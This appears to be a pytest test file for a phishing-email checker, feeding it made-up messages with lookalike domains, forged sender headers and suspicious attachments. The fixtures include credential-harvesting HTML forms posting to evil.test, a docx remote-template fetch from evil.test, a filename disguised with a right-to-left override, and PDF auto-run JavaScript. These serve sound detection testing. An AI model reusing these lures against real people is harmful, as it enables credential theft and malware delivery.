"""Phishing email check, on made-up messages."""
import base64, io, zipfile
from email.message import EmailMessage

import pytest
from cti.mailcheck import TEXT, Mail, warning

OWNED = {"bank-one.example": "Bank One", "uni-one.example": "University One"}
PROGRAM = b"MZ" + b"\0" * 60


def make(frm="Ali <ali@partner.example>", subject="Hello", text="", html="", files=(), **heads):
    m = EmailMessage()
    m["From"], m["To"], m["Subject"], m["Date"] = frm, "sara@uni-one.example", subject, "Tue, 22 Dec 2026 10:00:00 +0200"
    for k, v in heads.items():
        m[k.replace("_", "-")] = v
    m.set_content(text or "Hello")
    if html:
        m.add_alternative(html, subtype="html")
    for name, data in files:
        m.add_attachment(data, maintype="application", subtype="octet-stream", filename=name)
    return m.as_bytes()


def judge(raw, known=None):
    return Mail(raw).judge(OWNED, known or {})


def keys(r, level=None):
    return {f["key"] for f in r["findings"] if level in (None, f["level"])}


def zipped(**files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for n, d in files.items():
            z.writestr(n.replace("__", "."), d)
    return b.getvalue()


GOOD = {"Authentication_Results": "mx.uni-one.example; spf=pass; dkim=pass; dmarc=pass", "Return_Path": "<ali@partner.example>"}


def test_a_normal_mail_is_quiet():
    r = judge(make(html='<a href="https://partner.example/a">Report</a> <a href="https://www.partner.example">www.partner.example</a>', files=[("report.pdf", b"%PDF-1.7 /URI (https://partner.example/x)"), ("photos.zip", zipped(a__jpg=b"\xff\xd8"))], **GOOD))
    assert r["verdict"] == "clear" and not r["findings"] and not r["block"]


def test_credential_phishing():
    r = judge(make("Bank One Support <help@bank-0ne.example>", "عاجل: سيتم تعليق حسابك", html='<a href="https://bank-one.example.login.evil.test/?e=sara@uni-one.example">https://bank-one.example/login</a>', Reply_To="x@other.test", Received="from bad ([5.5.5.5]) by mx.uni-one.example; Tue"),
              {"5.5.5.5": 70})
    assert r["verdict"] == "bad" and {"linktrick", "lookalike", "known"} <= keys(r, "high") and {"reply", "display", "victim"} <= keys(r, "mid") and "push" in keys(r)
    assert ["domain", "bank-one.example.login.evil.test"] in r["block"] and ["domain", "bank-0ne.example"] in r["block"] and "Bank One" in r["imitates"]
    for k in ("en", "ar"):
        t = warning(r, {"name": "CERT", "name_ar": "فريق"}, k)
        assert "http" not in t and "bank-0ne[.]example" in t
    assert not any(w in t for w in ("imitates", "shows ", "opens ", "replies to"))


def test_forged_sender():
    r = judge(make("Dean <dean@uni-one.example>", Authentication_Results="mx; spf=fail; dmarc=fail"))
    assert "forged" in keys(r, "high") and not any(v == "uni-one.example" or v == "dean@uni-one.example" for _, v in r["block"])       # never tells you to block yourself


def test_only_the_newest_sender_check_counts():
    raw = b"Authentication-Results: mx.uni-one.example; spf=fail; dmarc=fail\r\nAuthentication-Results: faked; spf=pass; dmarc=pass\r\n" + make()
    assert judge(raw)["auth"] == {"spf": "fail", "dmarc": "fail"}


@pytest.mark.parametrize("name,data,key", [("bill.exe", PROGRAM, "runs"), ("bill.pdf", PROGRAM, "fake_type"), ("bill.pdf.js", b"x", "fake_type"), ("bill\u202efdp.exe", b"x", "fake_type"), ("a.zip", zipped(inv__lnk=b"x"), "runs"), ("a.docm", b"x", "macro"),
    ("a.docx", zipped(**{"[Content_Types]__xml": b"", "word/vbaProject__bin": b""}), "macro"), ("a.iso", b"x", "disk"), ("a.html", b'<form action="https://evil.test"><input type="password">', "html_form"),
    ("a.html", b"<script>document.write(unescape('%3Cinput type=%22password%22%3E'))</script>", "html_form"), ("a.pdf", b"%PDF-1.4 /OpenAction << /JavaScript", "pdfact"),
    ("a.docx", zipped(**{"[Content_Types]__xml": b"", "word/_rels/s__rels": b'<Relationship Type="http://x/attachedTemplate" Target="https://evil.test/t.dotm"/>'}), "template")])
def test_attachments(name, data, key):
    r = judge(make(files=[(name, data)], **GOOD))
    assert key in keys(r) and r["verdict"] != "clear"


@pytest.mark.parametrize("frm,bad", [("DHL Express <a@parcel.example>", 1), ("DHL Express <noreply@dhl.com>", 0), ("Microsoft <x@accountprotection.microsoft.com>", 0), ("lCloud <x@b.example>", 1), ("مايكروسوفت <x@b.example>", 1), ("Upstairs Cafe <x@b.example>", 0), ("Appleton Ltd <x@b.example>", 0)])
def test_borrowed_names(frm, bad):
    assert ("brand" in keys(judge(make(frm, **GOOD)))) == bool(bad)


def test_commas_in_the_name():
    r = judge(b"From: Microsoft account team ,_<x@evil.test>\r\nSubject: x\r\n\r\nhi")
    assert r["from"] == "x@evil.test" and "brand" in keys(r) and "sender" not in keys(r)


def test_broken_and_hostile_mail():
    for raw in (b"", b"hello", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1broken", b"PK\x03\x04"):
        with pytest.raises(ValueError):
            Mail(raw)
    deep = zipped(a__zip=zipped(a__zip=zipped(a__zip=zipped(a__zip=zipped(a__exe=PROGRAM)))))
    assert len(Mail(make(files=[("a.zip", deep)])).files) < 10
    judge(b"From: =?bad?q?x\r\nReceived: ;;;\r\nDate: never\r\nContent-Type: text/html; charset=nope\r\n\r\n<a href='http://[bad'>x</a><a href='https://a@b.test/'>y</a>")
    judge(make(html='<a href="https://xn--80ak6aa92e.com">x</a><a href="http://5.5.5.5/a">y</a>', files=[("x.zip", b"PK\x03\x04junk"), ("x.doc", b"\xd0\xcf\x11\xe0junk")]))


def test_every_text_has_two_languages():
    assert all(len(v) == 3 and v[0] in ("high", "mid", "low") and "{x}" in v[1] and "{x}" in v[2] for v in TEXT.values())


def test_a_pass_for_another_name_proves_nothing():
    f = "Dean <dean@uni-one.example>"
    r = judge(make(f, Authentication_Results="mx; spf=pass smtp.mailfrom=evil.test; dkim=none; dmarc=none"))
    assert "unproven" in keys(r) and r["verdict"] == "suspicious"
    assert "forged" in keys(judge(make(f, Authentication_Results="mx; spf=softfail smtp.mailfrom=evil.test; dkim=pass header.d=evil.test")))
    for ok in ("mx; dmarc=pass", "mx; spf=pass smtp.mailfrom=x@mail.uni-one.example; dmarc=none", "mx; spf=none; dkim=pass header.i=@uni-one.example"):
        assert not {"forged", "unproven", "authfail"} & keys(judge(make(f, Authentication_Results=ok)))


def test_big_shared_sites_are_not_blocked_by_name():
    u = "https://www.google.com/url?q=https://evil.test"
    r = judge(make(html=f'<a href="{u}">https://uni-one.example</a>', **GOOD))
    assert ["url", u] in r["block"] and not any(k == "domain" for k, _ in r["block"])
